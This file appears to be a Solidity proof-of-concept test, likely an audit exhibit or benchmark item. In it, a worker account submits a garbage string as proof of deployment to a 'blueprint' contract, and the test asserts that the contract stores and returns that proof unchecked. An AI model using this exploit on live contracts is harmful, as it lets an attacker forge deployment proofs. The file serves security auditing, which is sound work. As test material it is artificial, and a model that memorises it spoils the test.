// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_196_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address worker = workerAddress;
        _attacker(worker);

        bytes32 pid = bytes32(uint256(0x123456789));
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://example.com";

        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, serverURL);

        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, requestID);

        string memory garbage = "not-a-valid-proof-!!!";
        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, requestID, garbage);

        string memory stored = blueprint.getDeploymentProof(requestID);
        assertEq(stored, garbage, "arbitrary proof was not stored/returned");
    }
}
